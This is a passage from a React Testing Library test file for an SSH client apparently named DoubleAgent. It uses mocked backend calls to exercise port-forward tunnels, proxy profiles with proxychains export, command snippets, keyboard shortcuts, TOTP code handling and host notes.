      // Verify Port Forwarding modal opens
      expect(screen.getByRole('heading', { name: /Port Forwarding & Tunnels/i })).toBeInTheDocument();
      expect(screen.getByText(/No Port Forwarding Rules configured/i)).toBeInTheDocument();

      // 3. Click "+ New Forward Rule"
      const addRuleBtn = screen.getByRole('button', { name: /\+ New Forward Rule/i });
      fireEvent.click(addRuleBtn);

      // Verify form appears
      expect(screen.getByLabelText(/Rule Type/i)).toBeInTheDocument();

      // Configure a Local forward rule (-L 8080:localhost:80)
      const labelInput = screen.getByLabelText(/Rule Label/i);
      fireEvent.change(labelInput, { target: { value: 'Web Dashboard' } });

      const bindPortInput = screen.getByLabelText(/Bind Port/i);
      fireEvent.change(bindPortInput, { target: { value: '8080' } });

      const targetHostInput = screen.getByLabelText(/Target Host/i);
      fireEvent.change(targetHostInput, { target: { value: '127.0.0.1' } });

      const targetPortInput = screen.getByLabelText(/Target Port/i);
      fireEvent.change(targetPortInput, { target: { value: '80' } });

      // Save rule
      const saveBtn = screen.getByRole('button', { name: /Save Rule/i });
      fireEvent.click(saveBtn);

      // Rule should now be in the list
      expect(await screen.findByText('Web Dashboard')).toBeInTheDocument();
      expect(screen.getByText('Local -L')).toBeInTheDocument();
      expect(screen.getByText('INACTIVE')).toBeInTheDocument();

      // 4. Start tunnel on the active SSH session
      const startBtn = screen.getByRole('button', { name: /Start Tunnel/i });
      fireEvent.click(startBtn);

      // Tunnel should become active
      expect(await screen.findByText('ACTIVE')).toBeInTheDocument();
      expect(screen.getByText(/1 active connection/i)).toBeInTheDocument();

      // 5. Stop tunnel
      const stopBtn = screen.getByRole('button', { name: /Stop Tunnel/i });
      fireEvent.click(stopBtn);

      // Tunnel should return to inactive
      expect(await screen.findByText('INACTIVE')).toBeInTheDocument();

      // 6. Delete rule
      const deleteBtn = screen.getByRole('button', { name: /Delete/i });
      fireEvent.click(deleteBtn);

      // Empty state returns
      expect(await screen.findByText(/No Port Forwarding Rules configured/i)).toBeInTheDocument();

      // Close modal
      const closeBtn = screen.getByRole('button', { name: /Close Port Forwarding/i });
      fireEvent.click(closeBtn);
      expect(screen.queryByRole('heading', { name: /Port Forwarding & Tunnels/i })).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports modal backdrop click-to-close, unified Settings tabs, custom shortcuts, and starting tunnel with background host connection', async () => {
    let forwardRules: ForwardRule[] = [];
    let activeTunnels: ForwardTunnelStatus[] = [];
    let connectedSavedHostId = '';

    const mockApi = {
      HealthCheck: async () => 'ok',
      GetVaultSummary: async () => ({
        initialized: true,
        locked: false,
        hosts: [
          {
            id: 'host-prod-1',
            label: 'Production Web',
            address: '10.0.0.1',
            effectivePort: 22,
            effectiveUser: 'admin',
            color: '#10b981',
            authMethod: 'password',
            hasPassword: true,
            hasKey: false,
            keyId: '',
            groupId: '',
            tags: ['prod', 'web'],
          },
        ],
        groups: [],
        keys: [],
        passwordless: false,
        quickUnlockArmable: true,
        quickUnlockArmed: false,
      }),
      ListForwardRules: async () => forwardRules,
      SaveForwardRule: async (r: ForwardRule) => {
        forwardRules = [r];
      },
      DeleteForwardRule: async () => {
        forwardRules = [];
      },
      GetActiveTunnels: async () => activeTunnels,
      ConnectSavedHost: async (hId: string) => {
        connectedSavedHostId = hId;
        return 'sess-bg-prod-1';
      },
      StartForwardTunnel: async (_sessId: string, ruleId: string) => {
        activeTunnels = [
          {
            id: 'tun-bg-1',
            ruleId,
            sessionId: _sessId,
            type: 'L',
            bindAddress: '127.0.0.1',
            bindPort: 8080,
            targetHost: '127.0.0.1',
            targetPort: 80,
            status: 'active',
            bytesIn: 100,
            bytesOut: 200,
            activeConns: 1,
          },
        ];
        return 'tun-bg-1';
      },
      StopForwardTunnel: async () => {
        activeTunnels = [];
      },
    };

    (window as unknown as { go?: { main?: { App?: typeof mockApi } } }).go = {
      main: { App: mockApi },
    };

    try {
      render(<App />);

      // 1. Verify modal backdrop click closes Global Settings
      fireEvent.keyDown(window, { key: ',', ctrlKey: true });
      const settingsBackdrop = screen.getByRole('dialog', { name: 'Global Settings' });
      expect(settingsBackdrop).toBeInTheDocument();
      // Click on backdrop outer element
      fireEvent.click(settingsBackdrop);
      expect(screen.queryByRole('dialog', { name: 'Global Settings' })).not.toBeInTheDocument();

      // 2. Open Global Settings (Ctrl+,), test tabs: Appearance, Vault Security, Shortcuts
      fireEvent.keyDown(window, { key: ',', ctrlKey: true });
      const settingsModal = screen.getByRole('dialog', { name: 'Global Settings' });
      expect(settingsModal).toBeInTheDocument();

      // Switch to Vault & Security tab inside Settings
      const securityTab = screen.getByRole('tab', { name: /Vault & Security/i });
      fireEvent.click(securityTab);
      expect(screen.getByRole('tabpanel', { name: /Vault & Security Settings/i })).toBeInTheDocument();
      expect(screen.getByText(/Master Password & Encryption/i)).toBeInTheDocument();

      // Switch to Keyboard Shortcuts tab inside Settings
      const shortcutsTab = screen.getByRole('tab', { name: /Keyboard Shortcuts/i });
      fireEvent.click(shortcutsTab);
      expect(screen.getByRole('tabpanel', { name: /Keyboard Shortcuts Settings/i })).toBeInTheDocument();
      expect(screen.getByText(/Custom Hotkeys & Snippet Launchers/i)).toBeInTheDocument();

      // Add a custom shortcut
      const addShortcutBtn = screen.getByRole('button', { name: /\+ Add Custom Shortcut/i });
      fireEvent.click(addShortcutBtn);
      const recordBox = screen.getByText(/Click to record keys\.\.\./i);
      fireEvent.keyDown(recordBox, { key: 't', ctrlKey: true, altKey: true });
      fireEvent.click(screen.getByRole('button', { name: /Save Custom Shortcut/i }));
      expect(screen.getByText('Ctrl+Alt+T')).toBeInTheDocument();

      // Click on backdrop outer element to close Settings
      fireEvent.click(settingsModal);
      expect(screen.queryByRole('dialog', { name: 'Global Settings' })).not.toBeInTheDocument();

      // 3. Test starting tunnel when no active session exists (connects host in background)
      // Wait for vault hosts to load
      expect(await screen.findByText('Production Web')).toBeInTheDocument();

      // Open Port Forwarding modal via Networking & Pivoting menu
      fireEvent.click(screen.getByRole('button', { name: /Networking & Pivoting/i }));
      fireEvent.click(screen.getByRole('menuitem', { name: 'Port Forwarding' }));
      const forwardModal = screen.getByRole('dialog', { name: 'Port Forwarding & Tunnels' });
      expect(forwardModal).toBeInTheDocument();

      // Add a forward rule tied to host-prod-1
      const newRuleBtn = screen.getByRole('button', { name: /\+ New Forward Rule/i });
      fireEvent.click(newRuleBtn);
      fireEvent.change(screen.getByLabelText(/Rule Label/i), { target: { value: 'Auto-DB' } });
      fireEvent.change(screen.getByLabelText(/Associated Host/i), { target: { value: 'host-prod-1' } });
      fireEvent.click(screen.getByRole('button', { name: /Save Rule/i }));

      // With 0 active sessions, it should present "Connect Production Web & Start Tunnel"
      const connectAndStartBtn = await screen.findByRole('button', { name: /Connect Production Web & Start Tunnel/i });
      expect(connectAndStartBtn).toBeInTheDocument();

      // Click Connect & Start Tunnel
      fireEvent.click(connectAndStartBtn);

      // Verify it called ConnectSavedHost in the background and started tunnel
      expect(connectedSavedHostId).toBe('host-prod-1');
      expect(await screen.findByText('ACTIVE')).toBeInTheDocument();

      // Click backdrop of Port Forwarding modal to close it
      fireEvent.click(forwardModal);
      expect(screen.queryByRole('dialog', { name: 'Port Forwarding & Tunnels' })).not.toBeInTheDocument();

      // 4. Open Port Forwards sidebar panel to list, stop, and restart the rule
      fireEvent.click(screen.getByRole('button', { name: 'Port Forwards Panel' }));
      expect(screen.getByRole('heading', { name: 'Port Forwards' })).toBeInTheDocument();
      expect(await screen.findByText(/Auto-DB/i)).toBeInTheDocument();
      expect(screen.getByText('ACTIVE')).toBeInTheDocument();

      const sidebarStopBtn = screen.getByRole('button', { name: /^Stop$/i });
      fireEvent.click(sidebarStopBtn);
      expect(await screen.findByText('STOPPED')).toBeInTheDocument();

      const sidebarStartBtn = screen.getByRole('button', { name: /^Start$/i });
      fireEvent.click(sidebarStartBtn);
      expect(await screen.findByText('ACTIVE')).toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('manages Proxy Profiles (ProxyJump, ProxyCommand, SOCKS5) and exports proxychains.conf (F-14)', async () => {
    let savedProfile: unknown = null;

    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-bastion-1',
                label: 'Bastion EU',
                address: '10.0.0.1',
                effectivePort: 22,
                effectiveUser: 'root',
                groupId: '',
                identityId: '',
                tags: [],
                color: '',
                favorite: false,
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [
              {
                id: 'prof-socks-test',
                name: 'Corporate SOCKS5',
                type: 'socks5',
                socksAddress: '127.0.0.1:1080',
                hasPassword: false,
              },
            ],
          }),
          SaveProxyProfile: async (p: unknown) => {
            savedProfile = p;
          },
          DeleteProxyProfile: async () => { },
          ListProxyProfiles: async () => [],
          GetDefaultProxychainsOptions: async () => ({
            chainType: 'strict_chain',
            proxyDNS: true,
            quietMode: false,
            tcpReadTimeout: 15000,
            tcpConnectTimeout: 8000,
            proxies: [{ type: 'socks5', host: '127.0.0.1', port: 1080 }],
          }),
          GenerateProxychainsConfig: async () => {
            return '# proxychains.conf generated by DoubleAgent\nstrict_chain\nproxy_dns\n\n[ProxyList]\nsocks5 127.0.0.1 1080\n';
          },
          SaveProxychainsFile: async () => { },
          SaveHost: async () => { },
          SaveGroup: async () => { },
          ListForwardRules: async () => [],
          GetActiveTunnels: async () => [],
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Wait for initial vault load
      expect(await screen.findByText('Bastion EU')).toBeInTheDocument();

      // 1. Open Networking & Pivoting -> Proxy Profiles
      const toolsBtn = screen.getByRole('button', { name: /Networking & Pivoting/i });
      fireEvent.click(toolsBtn);
      const profilesMenuItem = screen.getByRole('menuitem', { name: /Proxy Profiles/i });
      fireEvent.click(profilesMenuItem);

      // Verify Proxy Profiles modal is open
      expect(screen.getByText(/Proxy Profiles & Bastion Chains/i)).toBeInTheDocument();
      expect(screen.getByText('Corporate SOCKS5')).toBeInTheDocument();

      // Click "+ New Proxy Profile"
      fireEvent.click(screen.getByRole('button', { name: /\+ New Proxy Profile/i }));
      fireEvent.change(screen.getByPlaceholderText(/e\.g\. AWS Production Bastion/i), {
        target: { value: 'AWS VPC Bastion' },
      });

      // Select Bastion EU from saved hosts
      const selectHost = screen.getByDisplayValue(/-- Select saved host --/i);
      fireEvent.change(selectHost, { target: { value: 'host-bastion-1' } });

      // Save Profile
      fireEvent.click(screen.getByRole('button', { name: /Save Profile/i }));
      expect(savedProfile).toBeTruthy();

      // 2. Open Export proxychains.conf from the modal
      fireEvent.click(screen.getByRole('button', { name: /Export proxychains\.conf/i }));
      expect(await screen.findByText(/RFC-compliant configuration for proxychains/i)).toBeInTheDocument();
      expect(await screen.findByText(/\[ProxyList\]/i)).toBeInTheDocument();

      // Verify Copy to Clipboard button is present
      const copyBtn = screen.getByRole('button', { name: /Copy to Clipboard/i });
      expect(copyBtn).toBeInTheDocument();

      // Close modal
      const closeButtons = screen.getAllByRole('button', { name: 'Close' });
      fireEvent.click(closeButtons[closeButtons.length - 1]);
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('manages Command Snippets with auto-injected context variables and variable query prompt before send (F-15)', async () => {
    let savedSnippet: unknown = null;
    let executedSnippetId = '';
    let executedSessionId = '';
    let executedUserVals: Record<string, string> = {};

    let currentSnippets: Array<{
      id: string;
      name: string;
      description?: string;
      body: string;
      tags?: string[];
      confirmBeforeRun?: boolean;
      variables?: Array<{ name: string; defaultValue?: string }>;
    }> = [
        {
          id: 'snip-tail-logs',
          name: 'Tail Nginx Logs',
          description: 'Streams recent web logs with custom count',
          body: 'tail -n {{LINES=50}} {{FILE=/var/log/nginx/access.log}}',
          tags: ['logs', 'nginx'],
          confirmBeforeRun: true,
          variables: [
            { name: 'LINES', defaultValue: '50' },
            { name: 'FILE', defaultValue: '/var/log/nginx/access.log' },
          ],
        },
      ];

    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetAppStatus: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-db-1',
                label: 'Production DB',
                address: '10.0.0.99',
                effectivePort: 5432,
                effectiveUser: 'postgres',
                tags: ['database'],
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [],
            snippets: currentSnippets,
          }),
          SaveSnippet: async (s: unknown) => {
            savedSnippet = s;
            const snip = s as {
              id?: string;
              name: string;
              body: string;
              description?: string;
              tags?: string[];
              confirmBeforeRun?: boolean;
            };
            currentSnippets = [
              ...currentSnippets,
              {
                id: snip.id || `snip-${Date.now()}`,
                name: snip.name,
                body: snip.body,
                description: snip.description,
                tags: snip.tags,
                confirmBeforeRun: snip.confirmBeforeRun,
              },
            ];
          },
          DeleteSnippet: async () => { },
          ListSnippets: async () => currentSnippets,
          GetSnippetContext: async () => ({
            hostId: 'host-db-1',
            hostLabel: 'Production DB',
            address: '10.0.0.99',
            ip: '10.0.0.99',
            port: 5432,
            username: 'postgres',
            workingDir: '/var/log/nginx',
            timestamp: '2026-11-06 19:00:00',
            date: '2026-11-06',
            time: '19:00:00',
          }),
          ResolveSnippetTemplate: async () => 'tail -n 100 /var/log/nginx/access.log',
          ExecuteSnippet: async (sid: string, snipId: string, vals: Record<string, string>) => {
            executedSessionId = sid;
            executedSnippetId = snipId;
            executedUserVals = vals;
          },
          ConnectSSH: async () => 'session-db-1',
          ConnectSavedHost: async () => 'session-db-1',
          WriteTerminal: async () => { },
          ResizeTerminal: async () => { },
          DisconnectSession: async () => { },
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Wait for initial vault load
      expect(await screen.findByText('Production DB')).toBeInTheDocument();

      // Connect to host to have an active session
      fireEvent.click(screen.getByRole('button', { name: /^Connect$/i }));
      expect(await screen.findByText(/Connected to Production DB/i)).toBeInTheDocument();

      // 1. Open Recon & Exploit -> Command Snippets & Variables
      const toolsBtn = screen.getByRole('button', { name: /Recon & Exploit/i });
      fireEvent.click(toolsBtn);
      const snippetsMenuItem = screen.getByRole('menuitem', { name: /Command Snippets/i });
      fireEvent.click(snippetsMenuItem);

      // Verify Snippets Manager modal is open
      expect(await screen.findByText('Command Snippets')).toBeInTheDocument();
      expect(screen.getByText('Tail Nginx Logs')).toBeInTheDocument();

      // 2. Click "New Snippet"
      fireEvent.click(screen.getByRole('button', { name: /^New Snippet$/i }));
      fireEvent.change(screen.getByPlaceholderText(/e\.g\. Inspect Nginx Logs/i), {
        target: { value: 'Ping Target Host' },
      });
      fireEvent.change(screen.getByPlaceholderText(/tail -n/i), {
        target: { value: 'ping -c {{COUNT=4}} {{HOST}}' },
      });
      fireEvent.change(screen.getByPlaceholderText(/e\.g\. web, logs, nginx/i), {
        target: { value: 'network, icmp' },
      });

      // Click quick insert button for variable
      expect(screen.getByText(/Detected Template Variables:/i)).toBeInTheDocument();

      // Save snippet
      fireEvent.click(screen.getByRole('button', { name: /Save Snippet/i }));
      expect(savedSnippet).toBeTruthy();

      // 3. Test running a snippet into active terminal session
      const runButtons = await screen.findAllByRole('button', { name: /^Run$/i });
      fireEvent.click(runButtons[0]);

      // Verify SnippetRunModal opened with auto-injected context and parameter fields
      expect(await screen.findByText(/Snippet Parameters & Injected Variables/i)).toBeInTheDocument();
      expect(screen.getByText(/Target Session:/i)).toBeInTheDocument();
      expect(screen.getByText(/Command Preview/i)).toBeInTheDocument();

      // Fill parameter
      const linesInput = screen.getByPlaceholderText(/Default: 50/i);
      fireEvent.change(linesInput, { target: { value: '100' } });

      // Run in terminal
      fireEvent.click(screen.getByRole('button', { name: /Run in Terminal/i }));
      expect(executedSnippetId).toBe('snip-tail-logs');
      expect(executedSessionId).toBe('session-db-1');
      expect(executedUserVals['LINES']).toBe('100');
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports Custom Shortcuts Manager, interactive key rebinding, conflict detection, and Tmux-style Leader Key prefix mode (F-18)', async () => {
    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetAppStatus: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-sc-1',
                label: 'Bastion Alpha',
                address: '192.168.1.1',
                effectivePort: 22,
                effectiveUser: 'admin',
                tags: ['bastion'],
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [],
            snippets: [
              {
                id: 'snip-status',
                name: 'Server Status',
                body: 'uptime && free -m',
                confirmBeforeRun: false,
              },
            ],
          }),
          ConnectSSH: async () => 'session-sc-1',
          ConnectSavedHost: async () => 'session-sc-1',
          WriteTerminal: async () => { },
          ResizeTerminal: async () => { },
          DisconnectSession: async () => { },
        },
      },
    };

    try {
      render(<App initialLocked={false} />);
      expect(await screen.findByText('Bastion Alpha')).toBeInTheDocument();

      // 1. Open Settings modal via shortcut (Ctrl+,)
      fireEvent.keyDown(window, { key: ',', ctrlKey: true });
      const settingsModal = screen.getByRole('dialog', { name: 'Global Settings' });
      expect(settingsModal).toBeInTheDocument();

      // Switch to Keyboard Shortcuts tab
      const shortcutsTab = screen.getByRole('tab', { name: /Keyboard Shortcuts/i });
      fireEvent.click(shortcutsTab);
      expect(screen.getByRole('tabpanel', { name: /Keyboard Shortcuts Settings/i })).toBeInTheDocument();

      // 2. Test Leader Key / Prefix Mode Toggle
      const leaderToggle = screen.getByLabelText(/Enable Leader Key Mode/i);
      expect(leaderToggle).not.toBeChecked();
      fireEvent.click(leaderToggle);
      expect(leaderToggle).toBeChecked();
      expect(screen.getByLabelText(/Leader Key Combination/i)).toBeInTheDocument();
      expect(screen.getByLabelText(/Leader Timeout/i)).toBeInTheDocument();

      // 3. Test Interactive Key Rebinding with Conflict Detection
      // Click Rebind on "Global Settings"
      const rebindButtons = screen.getAllByRole('button', { name: /Rebind/i });
      fireEvent.click(rebindButtons[0]);

      // Press a conflicting key combo (e.g. Ctrl+B which belongs to Toggle Sidebar)
      const recordBox = screen.getByText(/Press key combo\.\.\./i);
      fireEvent.keyDown(recordBox, { key: 'b', ctrlKey: true });
      expect(await screen.findByText(/Conflicts with:/i)).toBeInTheDocument();

      // Now press a non-conflicting combo: Ctrl+Shift+K
      fireEvent.keyDown(recordBox, { key: 'k', ctrlKey: true, shiftKey: true });
      expect(screen.getByText('Ctrl+Shift+K')).toBeInTheDocument();
      fireEvent.click(screen.getByRole('button', { name: /Save/i }));
      expect(screen.getByText('Ctrl+Shift+K')).toBeInTheDocument();

      // Reset that binding back to default
      const resetBtn = screen.getByRole('button', { name: /^Reset$/i });
      fireEvent.click(resetBtn);
      expect(screen.getByText('Ctrl+,')).toBeInTheDocument();

      // 4. Test Adding a Custom Shortcut bound to a Command Snippet
      const addCustomBtn = screen.getByRole('button', { name: /\+ Add Custom Shortcut/i });
      fireEvent.click(addCustomBtn);

      // Select target type: snippet
      const targetTypeSelect = screen.getByDisplayValue('System Action');
      fireEvent.change(targetTypeSelect, { target: { value: 'snippet' } });

      // Verify snippet dropdown appears with "⚡ Server Status"
      expect(screen.getByText(/Server Status/i)).toBeInTheDocument();

      // Record key for custom shortcut: Ctrl+Alt+S
      const customRecordBox = screen.getByText(/Click to record keys\.\.\./i);
      fireEvent.keyDown(customRecordBox, { key: 's', ctrlKey: true, altKey: true });
      fireEvent.click(screen.getByRole('button', { name: /Save Custom Shortcut/i }));

      // Verify custom shortcut was saved and is listed
      expect(screen.getByText('Run: Server Status')).toBeInTheDocument();
      expect(screen.getByText('Ctrl+Alt+S')).toBeInTheDocument();

      // Close settings modal
      fireEvent.click(screen.getByRole('button', { name: 'Close Settings' }));
      expect(screen.queryByRole('dialog', { name: 'Global Settings' })).not.toBeInTheDocument();

      // 5. Test Leader Key in action:
      // Press Ctrl+B to arm leader mode
      fireEvent.keyDown(window, { key: 'b', ctrlKey: true });
      // Verify visual leader status pill appears in header
      expect(screen.getByText(/LEADER \(Ctrl\+B\)/i)).toBeInTheDocument();

      // Press Escape to cancel leader mode
      fireEvent.keyDown(window, { key: 'Escape' });
      expect(screen.queryByText(/LEADER \(Ctrl\+B\)/i)).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports TOTP authenticator generator, live countdown, and terminal 2FA prompt injection (F-20)', async () => {
    let totpRecords = [
      {
        id: 'totp-1',
        label: 'secops@corp.internal',
        issuer: 'CorpBastion',
        algorithm: 'SHA1',
        digits: 6,
        period: 30,
        hostId: 'host-bastion-1',
      },
    ];
    let injectedSession: string | null = null;
    let injectedTotpId: string | null = null;

    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetAppStatus: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: false,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-bastion-1',
                label: 'Production Bastion',
                address: '10.0.0.1',
                effectivePort: 22,
                effectiveUser: 'admin',
                tags: ['bastion', 'prod'],
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [],
            snippets: [],
            totpRecords,
          }),
          ListTotpRecords: async () => totpRecords,
          GetAllTotpCodes: async () => [
            { id: 'totp-1', code: '123456', remainingSeconds: 27, period: 30 },
          ],
          GetTotpCode: async (id: string) => ({
            id,
            code: '123456',
            remainingSeconds: 27,
            period: 30,
          }),
          ParseOTPAuthURI: async () => ({
            label: 'alice@cloud',
            issuer: 'CloudOps',
            secret: 'JBSWY3DPEHPK3PXP',
            algorithm: 'SHA1',
            digits: 6,
            period: 30,
          }),
          SaveTotpRecord: async (rec: TotpRecord) => {
            totpRecords.push({
              id: rec.id || 'totp-2',
              label: rec.label,
              issuer: rec.issuer || '',
              algorithm: rec.algorithm || 'SHA1',
              digits: rec.digits || 6,
              period: rec.period || 30,
              hostId: rec.hostId || '',
            });
          },
          DeleteTotpRecord: async (id: string) => {
            totpRecords = totpRecords.filter((t) => t.id !== id);
          },
          InjectTotpCode: async (sessId: string, tId: string) => {
            injectedSession = sessId;
            injectedTotpId = tId;
          },
          ExportTotpTokens: async (format: string) => {
            if (format === 'json') {
              return JSON.stringify(totpRecords);
            }
            return totpRecords.map((r) => `otpauth://totp/${r.issuer}:${r.label}?secret=JBSWY3DPEHPK3PXP`).join('\n');
          },
          ImportTotpTokens: async () => {
            totpRecords.push({
              id: 'totp-imported',
              label: 'imported@test',
              issuer: 'ImportedService',
              algorithm: 'SHA1',
              digits: 6,
              period: 30,
              hostId: '',
            });
            return 1;
          },
          ConnectSSH: async () => 'session-bastion-2fa',
          ConnectSavedHost: async () => 'session-bastion-2fa',
          WriteTerminal: async () => { },
          ResizeTerminal: async () => { },
          DisconnectSession: async () => { },
        },
      },
    };

    // Mock clipboard
    let clipboardText = '';
    Object.assign(navigator, {
      clipboard: {
        writeText: async (text: string) => {
          clipboardText = text;
        },
      },
    });

    try {
      render(<App initialLocked={false} />);
      expect(await screen.findByText('Production Bastion')).toBeInTheDocument();

      // 1. Open Intel & Keys menu and click "TOTP Authenticator Generator"
      const toolsBtn = screen.getByRole('button', { name: /Intel & Keys/i });
      fireEvent.click(toolsBtn);

      const totpMenuItem = screen.getByRole('menuitem', { name: /TOTP Authenticator Generator/i });
      fireEvent.click(totpMenuItem);

      // 2. Verify modal opened with initial TOTP entry and 6-digit code format
      const modal = screen.getByRole('dialog', { name: 'TOTP Authenticator Generator' });
      expect(modal).toBeInTheDocument();
      expect(await screen.findByText('CorpBastion')).toBeInTheDocument();
      expect(screen.getByText('secops@corp.internal')).toBeInTheDocument();
      expect(screen.getByText('123 456')).toBeInTheDocument();
      expect(screen.getByText('27')).toBeInTheDocument(); // countdown seconds

      // 3. Test copy code to clipboard
      const copyBtn = screen.getByRole('button', { name: /Copy/i });
      fireEvent.click(copyBtn);
      expect(clipboardText).toBe('123456');

      // 4. Test adding new TOTP via URI parse
      const addBtn = screen.getByRole('button', { name: /Add Authenticator/i });
      fireEvent.click(addBtn);

      const uriInput = screen.getByPlaceholderText(/otpauth:\/\/totp\//i);
      fireEvent.change(uriInput, {
        target: { value: 'otpauth://totp/CloudOps:alice@cloud?secret=JBSWY3DPEHPK3PXP' },
      });

      const parseBtn = screen.getByRole('button', { name: 'Parse URI' });
      fireEvent.click(parseBtn);

      // Now manual form is visible with parsed fields
      expect(await screen.findByDisplayValue('CloudOps')).toBeInTheDocument();
      expect(screen.getByDisplayValue('alice@cloud')).toBeInTheDocument();

      const saveBtn = screen.getByRole('button', { name: 'Save to Encrypted Vault' });
      fireEvent.click(saveBtn);

      expect(totpRecords.length).toBe(2);

      // 4b. Test Export Modal
      const exportBtn = screen.getByRole('button', { name: /EXPORT/i });
      fireEvent.click(exportBtn);
      expect(await screen.findByText(/EXPORT TOTP AUTHENTICATOR BACKUP/i)).toBeInTheDocument();
      const copyExportBtn = screen.getByRole('button', { name: /COPY TO CLIPBOARD/i });
      fireEvent.click(copyExportBtn);
      expect(clipboardText).toContain('otpauth://totp');
      const closeExportBtns = screen.getAllByRole('button', { name: /CLOSE/i });
      fireEvent.click(closeExportBtns[closeExportBtns.length - 1]);

      // 4c. Test Import Modal
      const importBtn = screen.getByRole('button', { name: /IMPORT/i });
      fireEvent.click(importBtn);
      expect(await screen.findByText(/IMPORT TOTP AUTHENTICATOR BACKUP/i)).toBeInTheDocument();
      const importTextarea = screen.getByPlaceholderText(/otpauth:\/\/totp/i);
      fireEvent.change(importTextarea, {
        target: { value: 'otpauth://totp/ImportedService:imported@test?secret=JBSWY3DPEHPK3PXP' },
      });
      const executeImportBtn = screen.getByRole('button', { name: /IMPORT AUTHENTICATORS/i });
      fireEvent.click(executeImportBtn);
      expect(await screen.findByText(/Successfully imported 1 authenticator token!/i)).toBeInTheDocument();
      expect(totpRecords.length).toBe(3);

      // Close modal
      const closeBtn = screen.getByRole('button', { name: 'Close TOTP Authenticator' });
      fireEvent.click(closeBtn);

      // 5. Connect to host, open 2FA sidebar panel, and test terminal 2FA injection button
      const connectBtn = screen.getByRole('button', { name: /^Connect$/i });
      fireEvent.click(connectBtn);

      // Open 2FA / TOTP panel in the HOST section of the sidebar
      const sidebarTotpBtn = screen.getByRole('button', { name: '2FA and TOTP Panel' });
      fireEvent.click(sidebarTotpBtn);

      // Wait for 2FA sidebar header to show Quick Inject 2FA button
      const inject2faBtn = await screen.findByRole('button', { name: /2FA \/ TOTP/i });
      expect(inject2faBtn).toBeInTheDocument();

      // With multiple tokens (3 defined), clicking 2FA opens the reduced quick selector dialog
      fireEvent.click(inject2faBtn);
      const quickDialog = await screen.findByRole('dialog', { name: /Select 2FA Token to Inject/i });
      expect(quickDialog).toBeInTheDocument();

      // Click the insert button for the first token
      const insertButtons = screen.getAllByRole('button', { name: /INSERT/i });
      expect(insertButtons.length).toBeGreaterThan(0);
      fireEvent.click(insertButtons[0]);

      expect(injectedSession).toBe('session-bastion-2fa');
      expect(await screen.findByText(/TOTP 2FA code injected into active terminal prompt/i)).toBeInTheDocument();

      // Verify single token behavior: leave only 1 token in vault
      totpRecords.pop();
      totpRecords.pop();
      expect(totpRecords.length).toBe(1);
      injectedSession = null;
      injectedTotpId = null;

      fireEvent.click(inject2faBtn);
      await waitFor(() => {
        expect(injectedSession).toBe('session-bastion-2fa');
      });
      expect(injectedTotpId).toBe(totpRecords[0].id);
      expect(screen.queryByRole('dialog', { name: /Select 2FA Token to Inject/i })).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('manages Host Notes with folders, subpages, safe markdown rendering, and host drawer (F-17)', async () => {
    render(<App initialLocked={false} />);

    // 1. Add a host so we can link notes to it and test the Host Notes Drawer
    fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
    fireEvent.change(screen.getByLabelText('Host Label'), { target: { value: 'Core Router' } });
    fireEvent.change(screen.getByLabelText('Host IP or Hostname'), { target: { value: '10.0.0.254' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save Host' }));
    expect(await screen.findByText('Core Router')).toBeInTheDocument();

    // 2. Open Host Notes via Intel & Keys -> Host Notes & Docs
    fireEvent.click(screen.getByRole('button', { name: /Intel & Keys/i }));
    fireEvent.click(screen.getByRole('menuitem', { name: /Host Notes & Docs/i }));

    const notesDialog = screen.getByRole('dialog', { name: 'Host Notes & Documentation' });
    expect(notesDialog).toBeInTheDocument();

    // 3. Create a Folder
    fireEvent.click(screen.getByRole('button', { name: '+ Folder' }));
    expect(await screen.findByDisplayValue('New Folder')).toBeInTheDocument();

    // 4. Create a Note and edit its title & markdown body (including raw HTML to verify safe rendering)
    fireEvent.click(screen.getByRole('button', { name: '+ Note' }));
    const titleInput = await screen.findByLabelText('Note title');
    fireEvent.change(titleInput, { target: { value: 'BGP Runbook' } });

